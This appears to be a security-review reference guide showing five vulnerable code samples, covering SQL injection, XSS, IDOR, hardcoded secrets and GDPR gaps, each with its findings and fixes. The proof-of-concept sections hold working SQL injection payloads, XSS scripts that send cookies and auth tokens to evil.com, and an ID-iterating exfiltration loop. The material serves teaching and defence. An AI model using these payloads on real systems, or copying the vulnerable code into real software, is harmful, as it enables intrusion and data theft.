# Security Review Examples

Real-world security review examples demonstrating how Safeguard identifies and remediates vulnerabilities.

---

## Example 1: SQL Injection in User Search

### Context
Feature: User search functionality allowing admins to find users by username or email.

### Vulnerable Code
```javascript
// api/users.js
app.get('/api/admin/users/search', requireAdmin, async (req, res) => {
  const searchTerm = req.query.q;
  const query = `SELECT id, username, email, role FROM users WHERE username LIKE '%${searchTerm}%' OR email LIKE '%${searchTerm}%'`;

  const results = await db.query(query);
  res.json(results);
});
```

### Security Review

**Executive Summary**:
- **Overall Risk Level**: Critical
- **Total Findings**: 1 Critical
- **Recommendation**: Do Not Ship - Fix immediately

**Critical Findings**:

**Finding 1: SQL Injection in User Search**
- **Severity**: Critical
- **OWASP Category**: A03 - Injection
- **Risk**: Attacker can execute arbitrary SQL queries, potentially:
  - Dump entire users table (including password hashes)
  - Access other database tables
  - Modify or delete data
  - Escalate privileges to database admin
  - Execute operating system commands (via xp_cmdshell in SQL Server)

- **Location**: `api/users.js:4`

- **Evidence**:
```javascript
const query = `SELECT id, username, email, role FROM users WHERE username LIKE '%${searchTerm}%' OR email LIKE '%${searchTerm}%'`;
```

- **Proof of Concept**:
```bash
# Attacker sends this query:
GET /api/admin/users/search?q=' OR '1'='1' --

# Resulting SQL:
SELECT id, username, email, role FROM users
WHERE username LIKE '%' OR '1'='1' --%' OR email LIKE '%' OR '1'='1' --%'
# Returns ALL users (1=1 is always true)

# More malicious example:
GET /api/admin/users/search?q=' UNION SELECT id, username, password_hash, 'pwned' FROM users --

# Resulting SQL dumps password hashes:
SELECT id, username, email, role FROM users
WHERE username LIKE '%' UNION SELECT id, username, password_hash, 'pwned' FROM users --%'
```

- **Remediation**:
```javascript
// Option 1: Parameterized query (RECOMMENDED)
app.get('/api/admin/users/search', requireAdmin, async (req, res) => {
  const searchTerm = req.query.q;

  // Use parameterized query with placeholders
  const query = `
    SELECT id, username, email, role
    FROM users
    WHERE username LIKE ? OR email LIKE ?
  `;

  const searchPattern = `%${searchTerm}%`;
  const results = await db.query(query, [searchPattern, searchPattern]);

  res.json(results);
});

// Option 2: Use ORM (Sequelize example)
app.get('/api/admin/users/search', requireAdmin, async (req, res) => {
  const searchTerm = req.query.q;

  const results = await User.findAll({
    where: {
      [Op.or]: [
        { username: { [Op.like]: `%${searchTerm}%` } },
        { email: { [Op.like]: `%${searchTerm}%` } }
      ]
    },
    attributes: ['id', 'username', 'email', 'role']
  });

  res.json(results);
});

// Option 3: Input validation + escaping (LEAST PREFERRED)
app.get('/api/admin/users/search', requireAdmin, async (req, res) => {
  const searchTerm = req.query.q;

  // Validate input (alphanumeric, @, ., -, _)
  if (!/^[a-zA-Z0-9@.\-_]+$/.test(searchTerm)) {
    return res.status(400).json({ error: 'Invalid search term' });
  }

  // Still use parameterized query!
  const query = `SELECT id, username, email, role FROM users WHERE username LIKE ? OR email LIKE ?`;
  const searchPattern = `%${searchTerm}%`;
  const results = await db.query(query, [searchPattern, searchPattern]);

  res.json(results);
});
```

- **References**:
  - [OWASP SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
  - [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)

- **Testing**:
```bash
# Test with single quote
curl "http://localhost:3000/api/admin/users/search?q='"
# Should return error, not 500 internal server error

# Test with UNION attack
curl "http://localhost:3000/api/admin/users/search?q=' UNION SELECT 1,2,3,4 --"
# Should return empty results or error, not data

# Test with comment injection
curl "http://localhost:3000/api/admin/users/search?q=admin' --"
# Should search for "admin' --", not execute SQL comment
```

---

## Example 2: XSS in User Profile

### Context
Feature: User profile page displaying bio and custom "about me" section.

### Vulnerable Code
```javascript
// frontend/Profile.js
function Profile({ user }) {
  return (
    <div>
      <h1>{user.username}</h1>
      <div dangerouslySetInnerHTML={{ __html: user.bio }} />
      <div id="about"></div>
    </div>
  );
}

// Dynamically set about section
document.getElementById('about').innerHTML = user.aboutMe;
```

### Security Review

**Executive Summary**:
- **Overall Risk Level**: High
- **Total Findings**: 1 High, 1 Medium
- **Recommendation**: Fix High before shipping

**High Findings**:

**Finding 1: Stored XSS in User Bio**
- **Severity**: High
- **OWASP Category**: A03 - Injection (XSS)
- **Risk**: Attacker can inject malicious JavaScript that executes when other users view the profile:
  - Steal session tokens/cookies
  - Perform actions as the victim user
  - Redirect to phishing sites
  - Deface the page
  - Keylog user input

- **Location**: `frontend/Profile.js:5`

- **Evidence**:
```javascript
<div dangerouslySetInnerHTML={{ __html: user.bio }} />
```

- **Proof of Concept**:
```javascript
// Attacker sets bio to:
user.bio = "<script>fetch('https://evil.com/steal?cookie=' + document.cookie)</script>"

// When victim views profile, their cookies are sent to attacker
// Or more subtle:
user.bio = "<img src=x onerror=\"fetch('https://evil.com/steal?cookie=' + document.cookie)\">"

// Or session hijacking:
user.bio = "<script>window.location='https://evil.com/phishing?session=' + localStorage.getItem('authToken')</script>"
```

- **Remediation**:
```javascript
// Option 1: Remove dangerouslySetInnerHTML (RECOMMENDED if HTML not needed)
function Profile({ user }) {
  return (
    <div>
      <h1>{user.username}</h1>
      <div>{user.bio}</div> {/* React auto-escapes */}
    </div>
  );
}

// Option 2: Sanitize with DOMPurify (if HTML formatting is needed)
import DOMPurify from 'dompurify';

function Profile({ user }) {
  const sanitizedBio = DOMPurify.sanitize(user.bio, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: []
  });

  return (
    <div>
      <h1>{user.username}</h1>
      <div dangerouslySetInnerHTML={{ __html: sanitizedBio }} />
    </div>
  );
}

// Option 3: Use Markdown (safer alternative to raw HTML)
import ReactMarkdown from 'react-markdown';

function Profile({ user }) {
  return (
    <div>
      <h1>{user.username}</h1>
      <ReactMarkdown>{user.bio}</ReactMarkdown>
    </div>
  );
}

// Backend validation (defense in depth):
app.put('/api/user/profile', authenticateUser, async (req, res) => {
  const { bio } = req.body;

  // Server-side sanitization
  const sanitizedBio = DOMPurify.sanitize(bio, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
    ALLOWED_ATTR: []
  });

  await User.update({ bio: sanitizedBio }, { where: { id: req.user.id } });
  res.json({ success: true });
});
```

**Medium Findings**:

**Finding 2: DOM-based XSS in About Section**
- **Severity**: Medium
- **OWASP Category**: A03 - Injection (XSS)
- **Risk**: Similar to Finding 1, but requires user interaction or specific conditions

- **Location**: `frontend/Profile.js:11`

- **Evidence**:
```javascript
document.getElementById('about').innerHTML = user.aboutMe;
```

- **Remediation**:
```javascript
// Use textContent instead of innerHTML
document.getElementById('about').textContent = user.aboutMe;

// Or better yet, use React:
function Profile({ user }) {
  return (
    <div>
      <h1>{user.username}</h1>
      <div>{user.bio}</div>
      <div>{user.aboutMe}</div>
    </div>
  );
}
```

**Security Enhancements**:
1. Implement Content Security Policy (CSP):
```javascript
// helmet middleware in Express
const helmet = require('helmet');

app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'"],
    styleSrc: ["'self'", "'unsafe-inline'"], // Remove unsafe-inline if possible
    imgSrc: ["'self'", "data:", "https:"],
    connectSrc: ["'self'"],
    fontSrc: ["'self'"],
    objectSrc: ["'none'"],
    upgradeInsecureRequests: []
  }
}));
```

2. Set HttpOnly flag on session cookies (prevents JavaScript access):
```javascript
app.use(session({
  secret: process.env.SESSION_SECRET,
  cookie: {
    httpOnly: true,
    secure: true, // HTTPS only
    sameSite: 'strict'
  }
}));
```

---

## Example 3: Broken Access Control in API

### Context
Feature: Document management API allowing users to view and edit their documents.

### Vulnerable Code
```javascript
// api/documents.js
app.get('/api/documents/:id', authenticateUser, async (req, res) => {
  const document = await Document.findById(req.params.id);

  if (!document) {
    return res.status(404).json({ error: 'Not found' });
  }

  res.json(document);
});

app.put('/api/documents/:id', authenticateUser, async (req, res) => {
  const { title, content } = req.body;

  const document = await Document.findByIdAndUpdate(
    req.params.id,
    { title, content },
    { new: true }
  );

  res.json(document);
});

app.delete('/api/documents/:id', authenticateUser, async (req, res) => {
  await Document.findByIdAndDelete(req.params.id);
  res.json({ success: true });
});
```

### Security Review

**Executive Summary**:
- **Overall Risk Level**: Critical
- **Total Findings**: 1 Critical (3 instances)
- **Recommendation**: Do Not Ship - Critical IDOR vulnerability

**Critical Findings**:

**Finding 1: Insecure Direct Object Reference (IDOR)**
- **Severity**: Critical
- **OWASP Category**: A01 - Broken Access Control
- **Risk**: Any authenticated user can access, modify, or delete ANY document by simply changing the document ID in the URL. This allows:
  - Reading other users' private documents
  - Modifying other users' documents
  - Deleting other users' documents
  - Mass data exfiltration (iterate through IDs)

- **Locations**:
  - GET `/api/documents/:id` - `api/documents.js:2`
  - PUT `/api/documents/:id` - `api/documents.js:12`
  - DELETE `/api/documents/:id` - `api/documents.js:23`

- **Evidence**:
```javascript
// No ownership check!
const document = await Document.findById(req.params.id);
// Missing: if (document.userId !== req.user.id) { ... }
```

- **Proof of Concept**:
```bash
# User A (ID: 123) creates document (returns document ID: doc456)
curl -X POST http://api.com/documents -H "Authorization: Bearer user_a_token" \
  -d '{"title": "Private", "content": "Secret info"}'
# Response: { "id": "doc456", ... }

# User B (ID: 789) can access User A's document:
curl http://api.com/documents/doc456 -H "Authorization: Bearer user_b_token"
# Response: { "id": "doc456", "title": "Private", "content": "Secret info" }

# User B can modify User A's document:
curl -X PUT http://api.com/documents/doc456 -H "Authorization: Bearer user_b_token" \
  -d '{"title": "Hacked", "content": "Owned"}'

# User B can delete User A's document:
curl -X DELETE http://api.com/documents/doc456 -H "Authorization: Bearer user_b_token"

# Mass data exfiltration (iterate through IDs):
for i in {1..1000}; do
  curl http://api.com/documents/doc$i -H "Authorization: Bearer user_b_token"
done
```

- **Remediation**:
```javascript
// GET: Verify ownership before returning
app.get('/api/documents/:id', authenticateUser, async (req, res) => {
  const document = await Document.findOne({
    _id: req.params.id,
    userId: req.user.id // CRITICAL: Verify ownership
  });

  if (!document) {
    return res.status(404).json({ error: 'Not found' });
    // Don't reveal if document exists but belongs to someone else
  }

  res.json(document);
});

// PUT: Verify ownership before updating
app.put('/api/documents/:id', authenticateUser, async (req, res) => {
  const { title, content } = req.body;

  // Validate input
  if (!title || !content) {
    return res.status(400).json({ error: 'Title and content required' });
  }

  const document = await Document.findOneAndUpdate(
    {
      _id: req.params.id,
      userId: req.user.id // CRITICAL: Verify ownership
    },
    { title, content },
    { new: true }
  );

  if (!document) {
    return res.status(404).json({ error: 'Not found' });
  }

  res.json(document);
});

// DELETE: Verify ownership before deleting
app.delete('/api/documents/:id', authenticateUser, async (req, res) => {
  const document = await Document.findOneAndDelete({
    _id: req.params.id,
    userId: req.user.id // CRITICAL: Verify ownership
  });

  if (!document) {
    return res.status(404).json({ error: 'Not found' });
  }

  res.json({ success: true });
});

// Alternative: Middleware approach
async function requireDocumentOwnership(req, res, next) {
  const document = await Document.findById(req.params.id);

  if (!document) {
    return res.status(404).json({ error: 'Not found' });
  }

  if (document.userId.toString() !== req.user.id.toString()) {
    return res.status(403).json({ error: 'Forbidden' });
  }

  req.document = document;
  next();
}

app.get('/api/documents/:id', authenticateUser, requireDocumentOwnership, (req, res) => {
  res.json(req.document);
});

app.put('/api/documents/:id', authenticateUser, requireDocumentOwnership, async (req, res) => {
  const { title, content } = req.body;
  req.document.title = title;
  req.document.content = content;
  await req.document.save();
  res.json(req.document);
});

app.delete('/api/documents/:id', authenticateUser, requireDocumentOwnership, async (req, res) => {
  await req.document.remove();
  res.json({ success: true });
});
```

- **Testing**:
```javascript
// Automated test to catch IDOR
describe('Documents API - Authorization', () => {
  let userAToken, userBToken, documentId;

  beforeEach(async () => {
    userAToken = await loginAs('userA');
    userBToken = await loginAs('userB');

    // User A creates document
    const res = await request(app)
      .post('/api/documents')
      .set('Authorization', `Bearer ${userAToken}`)
      .send({ title: 'Private', content: 'Secret' });
    documentId = res.body.id;
  });

  it('should not allow User B to read User A\'s document', async () => {
    const res = await request(app)
      .get(`/api/documents/${documentId}`)
      .set('Authorization', `Bearer ${userBToken}`);

    expect(res.status).toBe(404); // Or 403
  });

  it('should not allow User B to update User A\'s document', async () => {
    const res = await request(app)
      .put(`/api/documents/${documentId}`)
      .set('Authorization', `Bearer ${userBToken}`)
      .send({ title: 'Hacked', content: 'Owned' });

    expect(res.status).toBe(404); // Or 403
  });

  it('should not allow User B to delete User A\'s document', async () => {
    const res = await request(app)
      .delete(`/api/documents/${documentId}`)
      .set('Authorization', `Bearer ${userBToken}`);

    expect(res.status).toBe(404); // Or 403
  });
});
```

- **References**:
  - [OWASP IDOR](https://owasp.org/www-community/attacks/Insecure_Direct_Object_Reference)
  - [CWE-639: Authorization Bypass](https://cwe.mitre.org/data/definitions/639.html)

---

## Example 4: Exposed Secrets in Code

### Context
Feature: Email notification service using SendGrid API.

### Vulnerable Code
```javascript
// services/email.js
const sgMail = require('@sendgrid/mail');

sgMail.setApiKey('SG.abc123def456ghi789jkl012mno345pqr678stu901vwx234yz');

async function sendEmail(to, subject, body) {
  const msg = {
    to: to,
    from: 'noreply@example.com',
    subject: subject,
    html: body
  };

  await sgMail.send(msg);
}

module.exports = { sendEmail };
```

```javascript
// config/database.js
const mongoose = require('mongoose');

mongoose.connect('mongodb://admin:SuperSecret123@db.example.com:27017/myapp');
```

### Security Review

**Executive Summary**:
- **Overall Risk Level**: Critical
- **Total Findings**: 2 Critical
- **Recommendation**: Do Not Ship - Rotate secrets immediately

**Critical Findings**:

**Finding 1: Hardcoded API Key in Source Code**
- **Severity**: Critical
- **OWASP Category**: A02 - Cryptographic Failures
- **Risk**:
  - API key exposed in version control (Git history)
  - Anyone with access to repository can use the API key
  - Attacker can send emails from your domain (phishing)
  - Attacker can consume your SendGrid quota
  - Difficult to rotate (requires code change and deployment)

- **Location**: `services/email.js:3`

- **Evidence**:
```javascript
sgMail.setApiKey('SG.abc123def456ghi789jkl012mno345pqr678stu901vwx234yz');
```

- **Remediation**:
```javascript
// services/email.js
const sgMail = require('@sendgrid/mail');

// Load from environment variable
const SENDGRID_API_KEY = process.env.SENDGRID_API_KEY;

if (!SENDGRID_API_KEY) {
  throw new Error('SENDGRID_API_KEY environment variable not set');
}

sgMail.setApiKey(SENDGRID_API_KEY);

async function sendEmail(to, subject, body) {
  const msg = {
    to: to,
    from: 'noreply@example.com',
    subject: subject,
    html: body
  };

  await sgMail.send(msg);
}

module.exports = { sendEmail };
```

**Finding 2: Hardcoded Database Credentials**
- **Severity**: Critical
- **OWASP Category**: A02 - Cryptographic Failures
- **Risk**:
  - Database password exposed in version control
  - Full database access if repository is compromised
  - Data breach (read all user data)
  - Data loss (delete or modify data)

- **Location**: `config/database.js:3`

- **Evidence**:
```javascript
mongoose.connect('mongodb://admin:SuperSecret123@db.example.com:27017/myapp');
```

- **Remediation**:
```javascript
// config/database.js
const mongoose = require('mongoose');

const DB_CONNECTION_STRING = process.env.DATABASE_URL;

if (!DB_CONNECTION_STRING) {
  throw new Error('DATABASE_URL environment variable not set');
}

mongoose.connect(DB_CONNECTION_STRING, {
  useNewUrlParser: true,
  useUnifiedTopology: true
});

// .env file (NOT committed to version control!)
// DATABASE_URL=mongodb://admin:SuperSecret123@db.example.com:27017/myapp
// SENDGRID_API_KEY=SG.abc123def456ghi789jkl012mno345pqr678stu901vwx234yz

// .gitignore (ensure .env is ignored)
.env
.env.local
.env.production
```

**Immediate Actions Required**:
1. **Rotate compromised secrets**:
   - Generate new SendGrid API key (revoke old one)
   - Change database password
   - Update production environment variables

2. **Remove from Git history**:
```bash
# Use git-filter-repo or BFG Repo-Cleaner
git filter-repo --invert-paths --path services/email.js
git filter-repo --invert-paths --path config/database.js

# Or use BFG
bfg --replace-text passwords.txt
```

3. **Prevent future commits**:
```bash
# Install git-secrets
brew install git-secrets

# Set up hooks
git secrets --install
git secrets --register-aws

# Add custom patterns
git secrets --add 'SG\.[a-zA-Z0-9]{22}\.[a-zA-Z0-9]{43}'
git secrets --add 'mongodb://[^:]+:[^@]+@'
```

**Security Enhancements**:
1. Use secrets manager (AWS Secrets Manager, Azure Key Vault, HashiCorp Vault)
2. Enable GitHub Secret Scanning
3. Run automated secrets detection in CI/CD:
```yaml
# .github/workflows/security.yml
name: Security Scan
on: [push, pull_request]
jobs:
  secret-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v2
      - name: TruffleHog
        uses: trufflesecurity/trufflehog@main
        with:
          path: ./
          base: main
          head: HEAD
```

- **References**:
  - [OWASP Secrets Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html)
  - [CWE-798: Hard-coded Credentials](https://cwe.mitre.org/data/definitions/798.html)

---

## Example 5: GDPR Compliance Violation

### Context
Feature: User analytics tracking for marketing insights.

### Vulnerable Code
```javascript
// No privacy policy link
// No cookie consent banner
// No data export functionality
// No account deletion functionality

// analytics.js
import Analytics from 'analytics';

const analytics = Analytics({
  app: 'myapp',
  plugins: [
    googleAnalytics({ trackingId: 'UA-XXXXX-Y' }),
    facebookPixel({ pixelId: '123456789' }),
    hotjar({ hjid: '123456', hjsv: '6' })
  ]
});

// Track everything by default
analytics.page();
analytics.track('User Signup', {
  email: user.email,
  name: user.name,
  ip: req.ip,
  phone: user.phone
});
```

### Security Review

**Executive Summary**:
- **Overall Risk Level**: High
- **Total Findings**: 5 High (GDPR violations)
- **Recommendation**: Fix before deploying to EU users
- **Potential Penalty**: Up to €20M or 4% of annual revenue

**High Findings - GDPR Violations**:

**Finding 1: No Cookie Consent Banner**
- **Severity**: High
- **Regulation**: GDPR Article 6 (Lawful Basis), ePrivacy Directive
- **Risk**: Fines up to €20M or 4% of revenue
- **Evidence**: Analytics cookies set without user consent
- **Remediation**:
```javascript
// Install cookie consent library
import CookieConsent from 'react-cookie-consent';

function App() {
  return (
    <>
      <CookieConsent
        location="bottom"
        buttonText="Accept"
        declineButtonText="Decline"
        enableDeclineButton
        onAccept={() => {
          // Only initialize analytics after consent
          analytics.page();
        }}
        onDecline={() => {
          // Don't load analytics
        }}
      >
        We use cookies to improve your experience. See our{' '}
        <a href="/privacy">Privacy Policy</a> for details.
      </CookieConsent>
      {/* Rest of app */}
    </>
  );
}
```

**Finding 2: No Privacy Policy**
- **Severity**: High
- **Regulation**: GDPR Article 13 (Information to be provided)
- **Risk**: Users unaware of data collection and rights
- **Remediation**: Create privacy policy including:
  - What data is collected
  - Why it's collected (purpose)
  - Legal basis for processing
  - How long data is retained
  - Third parties data is shared with (Google Analytics, Facebook, Hotjar)
  - User rights (access, rectification, erasure, portability)
  - Contact information for data controller
  - Right to lodge complaint with supervisory authority

**Finding 3: No Data Export Functionality**
- **Severity**: High
- **Regulation**: GDPR Article 15 (Right of Access), Article 20 (Right to Data Portability)
- **Risk**: Cannot comply with data access requests
- **Remediation**:
```javascript
// api/user.js
app.get('/api/user/export', authenticateUser, async (req, res) => {
  const userId = req.user.id;

  // Gather all user data
  const userData = {
    profile: await User.findById(userId),
    orders: await Order.find({ userId }),
    preferences: await Preferences.find({ userId }),
    analytics: await AnalyticsEvent.find({ userId }),
    // Include ALL user data
  };

  // Return as JSON (machine-readable format)
  res.setHeader('Content-Disposition', 'attachment; filename=user-data.json');
  res.json(userData);
});

// Frontend
function Settings() {
  return (
    <button onClick={() => {
      fetch('/api/user/export')
        .then(res => res.blob())
        .then(blob => {
          const url = window.URL.createObjectURL(blob);
          const a = document.createElement('a');
          a.href = url;
          a.download = 'my-data.json';
          a.click();
        });
    }}>
      Export My Data
    </button>
  );
}
```

**Finding 4: No Account Deletion Functionality**
- **Severity**: High
- **Regulation**: GDPR Article 17 (Right to Erasure)
- **Risk**: Cannot comply with deletion requests
- **Remediation**:
```javascript
// api/user.js
app.delete('/api/user/account', authenticateUser, async (req, res) => {
  const userId = req.user.id;

  // Delete user data (or anonymize if legal retention required)
  await User.findByIdAndDelete(userId);
  await Order.updateMany({ userId }, {
    $set: {
      userId: null,
      anonymized: true,
      email: 'deleted@example.com',
      name: 'Deleted User'
    }
  });
  // Keep anonymized order history for accounting/tax purposes

  await Preferences.deleteMany({ userId });
  await AnalyticsEvent.deleteMany({ userId });

  // Invalidate session
  req.session.destroy();

  res.json({ message: 'Account deleted successfully' });
});

// Frontend
function Settings() {
  return (
    <button onClick={() => {
      if (confirm('Are you sure? This cannot be undone.')) {
        fetch('/api/user/account', { method: 'DELETE' })
          .then(() => {
            alert('Account deleted');
            window.location.href = '/';
          });
      }
    }}>
      Delete My Account
    </button>
  );
}
```

**Finding 5: Excessive Data Collection in Analytics**
- **Severity**: Medium
- **Regulation**: GDPR Article 5 (Data Minimization)
- **Risk**: Collecting more data than necessary
- **Evidence**: Tracking email, name, phone, IP address
- **Remediation**:
```javascript
// Don't send PII to third-party analytics
analytics.track('User Signup', {
  // Use pseudonymous user ID instead of PII
  userId: hashUserId(user.id),
  // Don't send: email, name, phone, IP
});

// If demographics needed, anonymize
analytics.track('User Signup', {
  ageRange: '25-34', // Not exact birthdate
  country: 'US', // Not exact location
  // No identifiable information
});
```

**Compliance Checklist**:
- [ ] Privacy policy published and accessible
- [ ] Cookie consent banner (opt-in, not opt-out)
- [ ] Data export functionality (JSON or CSV)
- [ ] Account deletion functionality
- [ ] Data retention policy documented
- [ ] Audit logs for data access
- [ ] Consent records maintained
- [ ] Data Processing Agreements with vendors (Google, Facebook, Hotjar)
- [ ] GDPR-compliant cookie policy

---

## Summary

These examples demonstrate common vulnerabilities found in real-world applications:

1. **SQL Injection**: Always use parameterized queries, never string concatenation
2. **XSS**: Sanitize user input, use CSP, avoid `innerHTML` and `dangerouslySetInnerHTML`
3. **IDOR**: Always verify resource ownership before access/modify/delete
4. **Exposed Secrets**: Use environment variables, rotate compromised secrets, scan for leaks
5. **GDPR Compliance**: Privacy policy, consent, data export, account deletion, data minimization

**Key Takeaways**:
- Security is not optional - these are critical vulnerabilities
- Defense in depth - use multiple layers of protection
- Assume breach - limit blast radius when attackers get in
- Test security - automated tests catch regressions
- Compliance matters - regulations have real penalties

Use these examples as references when conducting your own security reviews!
